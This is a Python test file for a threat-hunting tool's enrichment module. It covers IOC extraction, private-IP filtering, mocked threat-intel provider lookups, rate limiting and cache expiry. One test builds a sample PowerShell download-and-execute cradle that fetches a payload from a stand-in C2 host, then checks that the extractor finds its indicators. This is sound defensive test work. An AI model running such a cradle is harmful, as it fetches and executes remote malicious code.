"""Tests for Milestone 4: IOC extraction, private-IP filtering, providers, and caching."""

from __future__ import annotations

import base64
from datetime import UTC
from pathlib import Path
from typing import ClassVar

import httpx

from hosthunt.enrich import (
    AbuseIPDBProvider,
    EnrichmentService,
    MalwareBazaarProvider,
    OfflineMockProvider,
    ThreatIntelProvider,
    URLhausProvider,
    VirusTotalProvider,
    extract_iocs_from_event,
    is_public_ip,
)
from hosthunt.models import EnrichmentResult, NormalizedEvent
from hosthunt.storage import Storage


def test_private_and_reserved_ip_filtering() -> None:
    for ip in ("10.0.0.5", "172.16.5.4", "172.31.255.1", "192.168.1.100", "127.0.0.1", "169.254.10.2", "100.64.0.1", "::1", "fe80::1", "not-an-ip"):
        assert is_public_ip(ip) is False

    for pub in ("8.8.8.8", "185.220.101.45", "45.155.205.91", "1.1.1.1"):
        assert is_public_ip(pub) is True


def test_ioc_extraction_including_decoded_powershell() -> None:
    script = "IEX (New-Object Net.WebClient).DownloadString('http://evil-c2.example.com/payload.ps1'); Invoke-WebRequest http://185.220.101.45/stage2.exe"
    b64 = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    ev = NormalizedEvent(
        id=42,
        timestamp="2024-05-01T10:00:00Z",
        host="WS-01",
        event_id=1,
        image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line=f"powershell.exe -enc {b64}",
        hashes={
            "MD5": "44d88612fea8a8f36de82e1278abb02f",
            "SHA1": "3395856ce81f2b7382dee72602f798b642f14140",
            "SHA256": "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
            "IMPHASH": "abcdef",
        },
        dest_ip="10.0.0.8",  # Private IP must be ignored
    )
    iocs = extract_iocs_from_event(ev)
    pairs = {(i.ioc_type, i.value) for i in iocs}

    assert ("md5", "44d88612fea8a8f36de82e1278abb02f") in pairs
    assert ("sha1", "3395856ce81f2b7382dee72602f798b642f14140") in pairs
    assert ("sha256", "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f") in pairs
    assert ("url", "http://evil-c2.example.com/payload.ps1") in pairs
    assert ("domain", "evil-c2.example.com") in pairs
    assert ("ip", "185.220.101.45") in pairs
    assert ("ip", "10.0.0.8") not in pairs
    # Windows binary names must never be extracted as domains
    assert ("domain", "powershell.exe") not in pairs
    assert ("domain", "stage2.exe") not in pairs


def test_providers_with_mocked_http() -> None:
    # MalwareBazaar
    mb_transport = httpx.MockTransport(
        lambda req: httpx.Response(200, json={"query_status": "ok", "data": [{"signature": "AgentTesla"}]})
    )
    mb = MalwareBazaarProvider(api_key="k", client=httpx.Client(transport=mb_transport))
    res_mb = mb.lookup("sha256", "a" * 64)
    assert res_mb.verdict == "malicious"
    assert "AgentTesla" in res_mb.reason

    # URLhaus
    uh_transport = httpx.MockTransport(
        lambda req: httpx.Response(200, json={"query_status": "ok", "url_status": "online", "threat": "malware_download"})
    )
    uh = URLhausProvider(client=httpx.Client(transport=uh_transport))
    res_uh = uh.lookup("url", "http://bad.example/a.exe")
    assert res_uh.verdict == "malicious"
    assert res_uh.source == "urlhaus"

    # AbuseIPDB
    ab_transport = httpx.MockTransport(
        lambda req: httpx.Response(200, json={"data": {"abuseConfidenceScore": 92, "totalReports": 41}})
    )
    ab = AbuseIPDBProvider(api_key="k", client=httpx.Client(transport=ab_transport))
    res_ab = ab.lookup("ip", "185.220.101.45")
    assert res_ab.verdict == "malicious"
    assert "92%" in res_ab.reason

    # VirusTotal + rate limit verification
    sleeps: list[float] = []
    now = [100.0]

    def fake_clock() -> float:
        return now[0]

    def fake_sleep(sec: float) -> None:
        sleeps.append(sec)
        now[0] += sec

    vt_transport = httpx.MockTransport(
        lambda req: httpx.Response(
            200,
            json={"data": {"attributes": {"last_analysis_stats": {"malicious": 5, "suspicious": 1, "harmless": 60}}}},
        )
    )
    vt = VirusTotalProvider(
        api_key="k",
        min_interval_seconds=15.5,
        client=httpx.Client(transport=vt_transport),
        sleep_fn=fake_sleep,
        clock_fn=fake_clock,
    )
    r1 = vt.lookup("ip", "185.220.101.45")
    now[0] += 2.0
    r2 = vt.lookup("domain", "evil-c2.example.com")
    assert r1.verdict == "malicious"
    assert r2.verdict == "malicious"
    assert len(sleeps) == 1
    assert abs(sleeps[0] - 13.5) < 1e-6


def test_enrichment_service_caching_and_failure_isolation(tmp_path: Path) -> None:
    class BrokenProvider(ThreatIntelProvider):
        name = "broken"
        supported_types: ClassVar[set[str]] = {"ip"}

        def lookup(self, ioc_type: str, value: str) -> EnrichmentResult:
            raise RuntimeError("Simulated API outage")

    with Storage(tmp_path / "cache.db") as db:
        svc = EnrichmentService(
            storage=db,
            providers=[BrokenProvider(), OfflineMockProvider()],
            cache_ttl_hours=24.0,
        )
        first = svc.enrich_ioc("ip", "185.220.101.45")
        assert first.verdict == "malicious"
        assert first.source == "offline_mock"
        assert first.cached is False

        # Second lookup hits SQLite cache
        second = svc.enrich_ioc("ip", "185.220.101.45")
        assert second.cached is True
        assert second.verdict == "malicious"

        # If ALL providers fail, pipeline still returns unknown safely
        svc_broken = EnrichmentService(storage=db, providers=[BrokenProvider()], cache_ttl_hours=24.0)
        res_err = svc_broken.enrich_ioc("ip", "93.184.216.34")
        assert res_err.verdict == "unknown"
        assert "Simulated API outage" in res_err.reason


def test_enrichment_cache_ttl_expiration(tmp_path: Path) -> None:
    from datetime import datetime, timedelta

    with Storage(tmp_path / "ttl.db") as db:
        stale_ts = (datetime.now(UTC) - timedelta(hours=30)).strftime("%Y-%m-%dT%H:%M:%SZ")
        db.save_enrichment(
            EnrichmentResult(
                ioc_type="ip",
                value="185.220.101.45",
                verdict="unknown",
                source="stale_cache",
                reason="Old entry",
                checked_at=stale_ts,
            )
        )
        assert db.get_cached_enrichment("ip", "185.220.101.45", ttl_hours=24.0) is None

        svc = EnrichmentService(storage=db, providers=[OfflineMockProvider()], cache_ttl_hours=24.0)
        refreshed = svc.enrich_ioc("ip", "185.220.101.45")
        assert refreshed.cached is False
        assert refreshed.verdict == "malicious"
        assert refreshed.source == "offline_mock"
